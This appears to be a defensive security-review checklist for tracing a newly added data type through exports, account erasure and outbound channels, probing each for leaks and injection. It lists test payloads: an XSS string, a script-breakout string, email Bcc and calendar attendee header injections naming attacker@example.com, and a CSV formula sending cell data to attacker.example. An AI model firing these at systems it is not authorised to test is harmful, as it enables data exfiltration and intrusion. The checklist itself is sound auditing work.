# New-data-type checklist

Read this when the target adds a new kind of stored data. A new kind of data reaches more places than the change shows: exports, erasure, and every channel that sends data out. This checklist follows it to each one.

## When to run it

The new-data-type checklist runs when the target adds a kind of stored data (a table, a field holding personal data, a content type, an uploaded file kind).

Name the new data, who owns it (the person it is about, or the account that created it), and every place the code writes it. Done when each write site is listed with its file and line.

## Export

When the project lets a person export their data, ask two questions:

- Does the owner of the data get it in their export? Run the owner's export after creating a record, and look for the record.
- Does anyone else's export include it? Run the export as a second user in another account, and as a second user in the same account who shouldn't see it, and look for the record.

When the project has no export, write `not reachable — no export` and move on. Done when both questions have an answer from a run or from the code, with file and line.

## Erase

When the project lets a person or an admin erase an account or a person's data, ask: does erasing the owner remove the new data from every place the project controls? Check each:

- the main store;
- caches;
- search indexes;
- derived copies: thumbnails, summaries, aggregates, denormalized fields, copies in other tables;
- logs;
- backups, and how long they are kept.

The request sequence that proves a gap:

1. Create a record of the new data as the owner, and note its id.
2. Read it once through each place listed above, so caches and indexes hold it.
3. Erase the owner through the project's own erase path.
4. Ask for the record again through each place: by id, through search, through the cache or the route a cache serves, through any derived copy.
5. Any answer that still returns the data, or part of it, is a gap.

Done when each place has a result: removed, still there (a gap), or not used for this data.

## Exit channels

Data leaves the app through more than one channel. For each channel the new data reaches, ask two questions:

- **Leak:** can someone who shouldn't see the data reach it here? Probe: create the record as one user, then request the channel as a user in another account, as a user in the same account without the right role, and signed out. Any copy of the record in the answer is a leak.
- **Injection:** is the data escaped for this channel's format? Probe: store a value that breaks the format, then read it through the channel and check it comes back as text, not as structure.

The channels, with the injection value to try in each:

- **Pages:** `<img src=x onerror=alert(1)>`; it must show as text.
- **API responses:** the leak probe matters most; check list, detail, search and bulk routes, and fields nested inside other records.
- **Feeds** (RSS, Atom, JSON feeds): a value with `<` and `&`; also check private records stay out of public feeds.
- **Email:** in the body, the page payload; in a subject, sender name or reply-to, a value with a line break followed by `Bcc: attacker@example.com`. No new header may appear.
- **CSV and spreadsheet exports:** `=HYPERLINK("https://attacker.example/?d="&A1)` and values starting with `+`, `-`, `@`, a tab or a carriage return; the cell must not start with a formula character.
- **Calendar files:** a value with a line break followed by `ATTENDEE:mailto:attacker@example.com`, and a value longer than 75 bytes. No new property may appear, and long lines must be folded.
- **Webhooks:** whose URL the data goes to, and whether a user can point a webhook at another account's data.
- **Logs and error reports:** trigger an error while handling the record; personal data or secrets must not appear in the log line or the error report.
- **Search indexes and caches:** search as a user in another account for a word only the record holds; request the cached route as another user and signed out.
- **JSON inside HTML** (data embedded in a page for scripts): `</script><script>alert(1)</script>`; the page must not run it.

Done when every channel the data reaches has both questions answered by a probe or by the code, with file and line.

## What to write down

- Each gap becomes a finding in the report shape, with the request sequence that shows it as the exploit. Use category `privacy` for an export or erase gap, `data leak` for a leak, and `injection` for a format that isn't escaped.
- Each channel checked clean becomes a `handled` line in the Assessment, naming the control and its file and line.
- A channel or place that couldn't be checked goes in `Not checked`, with why.

Done when every channel and every place in Export and Erase appears once: as a finding, a `handled` line, a `not reachable` line, or in `Not checked`.
